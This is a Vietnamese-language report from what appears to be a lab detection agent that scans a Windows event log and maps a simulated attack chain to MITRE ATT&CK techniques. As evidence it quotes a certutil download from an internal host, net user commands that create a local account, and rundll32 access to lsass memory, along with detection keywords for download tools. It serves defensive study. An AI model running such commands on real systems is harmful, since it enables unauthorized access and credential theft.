# Báo cáo quét log Windows (agent ĐACN)

- Thời điểm tạo: 2026-12-07 15:46:47
- Log: `tuan7-t1-chuoi-tan-cong.evtx`
- Chế độ: Không SLM (luật + dấu vết bắt buộc)
- Cấu hình: ngưỡng 0.5, 3 ứng viên, mẫu chuỗi `mau_chuoi.json` (sha256 `4255be121581`), luật Startup tắt, commit `528acd4`
- 62 sự kiện, 7 phiên, đã xét 7 phiên

## Tổng kết

| Kết luận tấn công | Chưa xác nhận | SLM lỗi | Bình thường (dừng ở bước 2) |
|---|---|---|---|
| 1 | 0 | 0 | 6 |

| Phiên | Máy | Người dùng | Bắt đầu | Kết quả | Kỹ thuật | Điểm |
|---|---|---|---|---|---|---|
| #1 | DACN-LAB | DACN-LAB\lab | 2026-11-24 17:08:04 | Kết luận tấn công | T1136.001 | 0.989 |

## Phiên #1: Kết luận tấn công T1136.001

- Máy `DACN-LAB`, người dùng `DACN-LAB\lab`, LogonId `0x91427`
- 29 sự kiện, 1 cây tiến trình, 2026-11-24 17:08:04.271000 → 2026-11-24 17:12:43.741000 (UTC)
- Lý do: T1136.001 nằm trong ứng viên và đủ dấu vết bắt buộc (bước 5 kiểm chứng đạt).

**Bước 2. Ứng viên** (chuỗi 27 ký hiệu)

- T1136.001 Create Account: Local Account: điểm 0.989
- T1003.001 OS Credential Dumping: LSASS Memory (đánh cắp thông tin đăng nhập từ bộ nhớ LSASS): điểm 0.978
- T1105 Ingress Tool Transfer: điểm 0.974
- Đoạn khớp nhất: `TAO_TIEN_TRINH:whoami.exe > TAO_TIEN_TRINH:cmd.exe > TAO_TIEN_TRINH:reg.exe > SUA_REGISTRY:Run > TAO_TIEN_TRINH:net.exe > TAO_TIEN_TRINH:net1.exe`

**Bước 3. Dấu vết bắt buộc**

- T1136.001: ĐỦ
  - Tạo tài khoản cục bộ: net user ... /add, New-LocalUser
    - `17:10:20.611 [1] net.exe: "C:\WINDOWS\system32\net.exe" user dacntest MatKhauThu123! /add`
    - `17:10:20.635 [1] net1.exe: C:\WINDOWS\system32\net1 user dacntest MatKhauThu123! /add`
- T1003.001: ĐỦ
  - Đọc bộ nhớ lsass.exe (Event 10 có quyền PROCESS_VM_READ, trừ tiến trình hệ thống lúc khởi động)
    - `17:11:16.688 [10] rundll32.exe: C:\WINDOWS\system32\lsass.exe (quyền 0x1410)`
    - `17:11:16.698 [10] rundll32.exe: C:\WINDOWS\system32\lsass.exe (quyền 0x1fffff)`
- T1105: ĐỦ
  - Tải tệp từ xa: certutil -urlcache, bitsadmin /transfer, curl, wget, Invoke-WebRequest, DownloadFile...
    - `17:08:56.336 [1] certutil.exe: "C:\WINDOWS\system32\certutil.exe" -urlcache -split -f http://192.168.159.1:8000/a.txt a.txt`

**Bước 4. Không SLM**: chọn ứng viên điểm cao nhất có đủ dấu vết bắt buộc.

**Bước 5. Kiểm chứng T1136.001**: nằm trong ứng viên: có, đủ dấu vết: có, bằng chứng có thật trong log: 2/2

**Bằng chứng**

- `17:10:20.611 [1] net.exe: "C:\WINDOWS\system32\net.exe" user dacntest MatKhauThu123! /add`
- `17:10:20.635 [1] net1.exe: C:\WINDOWS\system32\net1 user dacntest MatKhauThu123! /add`

## Phiên bình thường có điểm cao nhất (dưới ngưỡng)

| Phiên | Máy | Người dùng | Số sự kiện | Ứng viên cao nhất | Điểm |
|---|---|---|---|---|---|
| #2 | DACN-LAB | NT AUTHORITY\SYSTEM | 8 | T1021.001 | 0.015 |
| #6 | DACN-LAB | DACN-LAB\lab | 1 | T1021.001 | 0.015 |
| #7 | DACN-LAB | DACN-LAB\lab | 1 | T1021.001 | 0.015 |
| #3 | DACN-LAB |  | 14 | T1003.001 | 0.004 |
| #4 | DACN-LAB |  | 8 | T1003.001 | 0.004 |
| #5 | DACN-LAB | DACN-LAB\lab | 1 | - | 0.000 |

